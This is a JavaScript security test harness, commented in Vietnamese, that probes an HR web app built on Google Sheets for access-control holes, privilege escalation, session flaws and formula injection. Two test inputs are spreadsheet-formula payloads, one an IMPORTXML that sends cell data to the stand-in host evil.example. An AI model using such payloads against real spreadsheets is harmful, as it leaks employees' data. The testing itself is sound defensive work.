// Kiểm thử bảo mật/phân quyền phía máy chủ trên Code.gs thật + dịch vụ giả lập.
const {makeEnv,seed,login,makeUsers}=require('./boot');
const R=[];const rec=(id,vuln,msg,ev)=>{R.push({id,vuln,msg,ev});console.log((vuln?'  ⚠ LỖI  ':'  ✓ OK   ')+id+' '+msg+(ev?' → '+String(ev).slice(0,200):''));};
const tryRun=(env,fn,arg)=>{try{return {ok:true,r:env.run(fn,arg)};}catch(e){return {ok:false,e:e.message};}};
const env=makeEnv();const s=seed(env);const A=login(env,'admin',s.temporaryPassword).token;
const users=makeUsers(env,A);const T={};for(const u in users)T[u]=login(env,u,users[u].temporaryPassword).token;
// --- Ảnh/Drive
const secret=env.addFile('scan-cccd-giam-doc.jpg','image/jpeg','BIMAT');
let x=tryRun(env,'getEmployeePhotoData',{_sessionToken:T.view1,id:secret.getId()});
rec('SEC-PHOTO-IDOR',x.ok&&String(x.r).startsWith('data:image'),'ROLE-VIEW đọc ảnh Drive bất kỳ của chủ script bằng ID',x.ok?String(x.r).slice(0,40):x.e);
x=tryRun(env,'updateEmployee',{_sessionToken:T.manager1,_originalCode:'NV001',HO_VA_TEN:'Nguyễn Văn 1',ANH_DAI_DIEN:secret.getId()});
rec('SEC-PHOTO-PUBLIC',x.ok&&secret.sharing==='ANYONE_WITH_LINK','Quản lý gán ảnh = tệp Drive bất kỳ → tệp bị chia sẻ công khai',secret.sharing||x.e);
// --- getEmployeeByKey
x=tryRun(env,'getEmployeeByKey','NV003');
x=(()=>{try{return {ok:true,r:env.ctx.getEmployeeByKey('NV003',T.user1)};}catch(e){return {ok:false,e:e.message};}})();
rec('SEC-EMPKEY-IDOR',x.ok&&x.r&&x.r.MA_NHAN_VIEN==='NV003','ROLE-USER (NV001) đọc hồ sơ NV003 qua getEmployeeByKey (API không dùng)',x.ok?JSON.stringify(x.r).slice(0,120):x.e);
// --- getAppData row filter
let d=env.run('getAppData',{_sessionToken:T.user1,sheets:['DM_NHAN_VIEN']});
rec('SEC-ROLEUSER-ROWS',d.DM_NHAN_VIEN.rows.length!==1,'ROLE-USER chỉ thấy hồ sơ của mình','số dòng='+d.DM_NHAN_VIEN.rows.length);
d=env.run('getAppData',{_sessionToken:T.view1,sheets:['DM_NHAN_VIEN']});
rec('SEC-LEVEL0',('SO_CCCD' in d.DM_NHAN_VIEN.rows[0])||('LUONG_CO_BAN' in d.DM_NHAN_VIEN.rows[0]),'ROLE-VIEW không nhận CCCD/lương',Object.keys(d.DM_NHAN_VIEN.rows[0]).join(','));
d=env.run('getAppData',{_sessionToken:T.manager1,sheets:['DM_NHAN_VIEN']});
rec('SEC-LEVEL1',('LUONG_CO_BAN' in d.DM_NHAN_VIEN.rows[0])||!('SO_CCCD' in d.DM_NHAN_VIEN.rows[0]),'Quản lý thấy CCCD, không thấy lương',Object.keys(d.DM_NHAN_VIEN.rows[0]).length+' cột');
// --- Leave: user1 tạo đơn cho người khác
x=tryRun(env,'saveLeaveRequest',{_sessionToken:T.user1,MA_NHAN_VIEN:'NV003',LOAI_NGHI:'Nghỉ phép năm',TU_NGAY:'2026-12-10',DEN_NGAY:'2026-12-11',LY_DO:'=IMPORTXML("https://evil.example/?q="&A1,"//a")'});
rec('SEC-LEAVE-OTHER',x.ok,'ROLE-USER (NV001) tạo đơn nghỉ đứng tên NV003',x.ok?x.r.id:x.e);
const ccHits=env.ss.getSheetByName('CC_NGHI_PHEP').formulaHits;
rec('SEC-FORMULA-LEAVE',ccHits.length>0,'Lý do đơn nghỉ bắt đầu bằng "=" được ghi thành CÔNG THỨC trên Sheet',ccHits[0]);
const leaveId=x.ok&&x.r.id;
x=tryRun(env,'saveLeaveRequest',{_sessionToken:T.manager1,MA_NHAN_VIEN:'NV002',LOAI_NGHI:'Bất kỳ chuỗi gì',TU_NGAY:'2026-12-20',DEN_NGAY:'2026-12-21'});
const own=x.ok&&x.r.id;
rec('BIZ-LEAVE-TYPE',x.ok,'Loại nghỉ không kiểm tra danh mục (chấp nhận chuỗi tùy ý)',x.ok?'chấp nhận':x.e);
x=tryRun(env,'updateLeaveRequestStatus',{_sessionToken:T.manager1,ID_DON_NGHI:own,TRANG_THAI:'Đã duyệt'});
rec('BIZ-LEAVE-SELF',x.ok,'Quản lý (NV002) tự duyệt đơn nghỉ của chính mình',x.ok?'duyệt được':x.e);
tryRun(env,'updateLeaveRequestStatus',{_sessionToken:T.manager1,ID_DON_NGHI:leaveId,TRANG_THAI:'Từ chối'});
x=tryRun(env,'updateLeaveRequestStatus',{_sessionToken:T.manager1,ID_DON_NGHI:leaveId,TRANG_THAI:'Đã duyệt'});
rec('BIZ-LEAVE-STATE',x.ok,'Đơn đã Từ chối vẫn chuyển sang Đã duyệt (không có máy trạng thái)',x.ok?'chuyển được':x.e);
x=tryRun(env,'saveLeaveRequest',{_sessionToken:T.manager1,MA_NHAN_VIEN:'NV001',LOAI_NGHI:'Nghỉ phép năm',TU_NGAY:'2026-01-01',DEN_NGAY:'2026-12-31'});
rec('BIZ-LEAVE-BALANCE',x.ok,'Đơn nghỉ 365 ngày được chấp nhận (không kiểm số ngày phép còn lại)',x.ok?'chấp nhận':x.e);
// --- Forms
x=tryRun(env,'saveFormRequest',{_sessionToken:T.user1,ID_BIEU_MAU:'FM_VAN_BAN_TU_DO',TIEU_DE:'=HYPERLINK("https://evil.example","Bấm")',DU_LIEU_MAU_JSON:'{}'});
const fh=env.ss.getSheetByName('PHIEU_BIEU_MAU').formulaHits;
rec('SEC-FORMULA-FORM',x.ok&&fh.length>0,'Tiêu đề phiếu bắt đầu bằng "=" thành CÔNG THỨC trên Sheet',x.ok?fh[0]:x.e);
const myForm=x.ok&&x.r.id;
d=env.run('getAppData',{_sessionToken:T.user1,sheets:['PHIEU_BIEU_MAU']});
rec('BIZ-ROLEUSER-OWNFORM',!d.PHIEU_BIEU_MAU.rows.some(r=>r.ID_PHIEU===myForm),'ROLE-USER lập phiếu không gắn nhân viên → tải lại không thấy phiếu của chính mình','số phiếu thấy='+d.PHIEU_BIEU_MAU.rows.length);
x=tryRun(env,'saveFormRequest',{_sessionToken:T.user1,ID_BIEU_MAU:'FM_VAN_BAN_TU_DO',MA_NHAN_VIEN:'NV003',TIEU_DE:'Quyết định giả',DU_LIEU_MAU_JSON:'{}'});
rec('SEC-FORM-OTHER',x.ok,'ROLE-USER lập phiếu đứng tên nhân viên khác (NV003)',x.ok?x.r.id:x.e);
const mgrForm=env.run('saveFormRequest',{_sessionToken:T.manager1,ID_BIEU_MAU:'FM_VAN_BAN_TU_DO',TIEU_DE:'Phiếu của quản lý',MA_NHAN_VIEN:'NV002',DU_LIEU_MAU_JSON:'{}'}).id;
const pdf=Buffer.from('%PDF-1.4 giả mạo').toString('base64');
x=tryRun(env,'saveFormPdf',{_sessionToken:T.user1,ID_PHIEU:mgrForm,PDF:pdf});
rec('SEC-FORMPDF-IDOR',x.ok,'ROLE-USER ghi đè LINK_PDF (PDF tự dựng) lên phiếu của người khác',x.ok?x.r.url:x.e);
// trạng thái phiếu
x=tryRun(env,'updateFormRequestStatus',{_sessionToken:T.manager1,ID_PHIEU:mgrForm,TRANG_THAI:'Chờ duyệt'});
rec('BIZ-FORM-WORKFLOW',!x.ok,'Phiếu mới lập (trạng thái "Đã lập") không trình/duyệt/hủy được qua updateFormRequestStatus',x.ok?'chuyển được':x.e);
// phiếu cũ trạng thái Nháp của người khác
const fs_=env.ss.getSheetByName('PHIEU_BIEU_MAU');const fm=env.ctx.headers_(fs_);const rowN=fs_.getLastRow();fs_.getRange(rowN,fm.columns.TRANG_THAI).setValue('Nháp');
x=tryRun(env,'updateFormRequestStatus',{_sessionToken:T.user1,ID_PHIEU:env.run('getAppData',{_sessionToken:A,sheets:['PHIEU_BIEU_MAU']}).PHIEU_BIEU_MAU.rows.slice(-1)[0].ID_PHIEU,TRANG_THAI:'Đã hủy'});
rec('SEC-FORMSTATUS-IDOR',x.ok,'ROLE-USER hủy phiếu (Nháp) do người khác lập',x.ok?'hủy được':x.e);
// --- HR docs
x=tryRun(env,'issueHrDocuments',{_sessionToken:T.it1,kind:'terminate',signDate:'2026-12-01',docs:[{codes:['NV003'],names:'X',payload:{}}]});
rec('BIZ-HRDOC-IT',x.ok,'Tài khoản Kỹ thuật (ROLE-IT) cấp số Quyết định chấm dứt HĐLĐ',x.ok?x.r.numbers.join(','):x.e);
// --- Escalation by IT
const mgrId=users.manager1.id;
x=tryRun(env,'resetSystemAccountPassword',{_sessionToken:T.it1,ID_NGUOI_DUNG:mgrId});
let take=x.ok&&tryRun(env,'loginLocal',{username:'manager1',password:x.r.temporaryPassword});
rec('SEC-IT-TAKEOVER',x.ok&&take&&take.ok,'ROLE-IT reset mật khẩu tài khoản Quản lý và đăng nhập thay (leo quyền ngang/dọc)',x.ok?'nhận mật khẩu tạm':x.e);
x=tryRun(env,'updateSystemAccount',{_sessionToken:T.it1,ID_NGUOI_DUNG:users.view1.id,MA_VAI_TRO:'ROLE-ADMIN'});
rec('SEC-IT-ADMIN',x.ok,'ROLE-IT gán vai trò Quản trị',x.ok?'được':x.e);
x=tryRun(env,'saveSystemPermissions',{_sessionToken:T.it1,items:[{MA_VAI_TRO:'ROLE-IT',MA_CHUC_NANG:'NHAN_SU',XEM:'Có'}]});
rec('SEC-IT-PERM',x.ok,'ROLE-IT sửa ma trận phân quyền',x.ok?'được':x.e);
// --- Session/login
x=tryRun(env,'getSessionContext','');rec('SEC-NOTOKEN',x.ok,'Gọi API không token',x.e);
x=tryRun(env,'getAppData',{_sessionToken:'abc',sheets:['DM_NHAN_VIEN']});rec('SEC-BADTOKEN',x.ok,'Gọi API token giả',x.e);
const tk=login(env,'view1',users.view1.temporaryPassword).token;env.run('logoutLocal',tk);x=tryRun(env,'getSessionContext',tk);
rec('SEC-LOGOUT',x.ok,'Token sau đăng xuất còn dùng được',x.ok?'còn':x.e);
let msgs=[];for(let i=0;i<6;i++){const y=tryRun(env,'loginLocal',{username:'admin',password:'sai-'+i});msgs.push(y.e);}
const after=tryRun(env,'loginLocal',{username:'admin',password:s.temporaryPassword});
rec('SEC-LOCKOUT-DOS',!after.ok,'Người lạ nhập sai 5 lần → khóa tài khoản admin 15 phút (khóa theo tài khoản, không theo nguồn)',after.ok?'không khóa':after.e);
const enumA=tryRun(env,'loginLocal',{username:'khong-ton-tai',password:'x'}).e;
rec('SEC-USER-ENUM',msgs[5]!==enumA,'Thông báo khác nhau giữa tài khoản có thật (bị khóa) và không tồn tại → dò được tên đăng nhập',msgs[5]+' | '+enumA);
x=tryRun(env,'changeLocalPassword',{_sessionToken:T.user1,currentPassword:users.user1.temporaryPassword,newPassword:'aaaaaaaa'});
rec('SEC-PASS-POLICY',x.ok,'Mật khẩu "aaaaaaaa" được chấp nhận (chỉ kiểm độ dài 8)',x.ok?'chấp nhận':x.e);
// session size
const props=env.props;const one=Object.keys(props).find(k=>k.startsWith('PHI_LONG_LOCAL_SESSION_'));
rec('PERF-SESSION-SIZE',true,'Kích thước 1 phiên trong Script Properties (giới hạn 500KB toàn bộ)',props[one].length+' byte → ~'+Math.floor(500000/props[one].length)+' phiên tối đa');
// Logger
rec('SEC-LOG-TEMP',env.logs.some(l=>/temporaryPassword/.test(l)),'setupLocalAuth ghi mật khẩu tạm vào Execution log','log có temporaryPassword');
require('fs').writeFileSync('sec-results.json',JSON.stringify(R,null,1));
console.log('Tổng: '+R.length+' kiểm tra, '+R.filter(r=>r.vuln).length+' xác nhận lỗi');
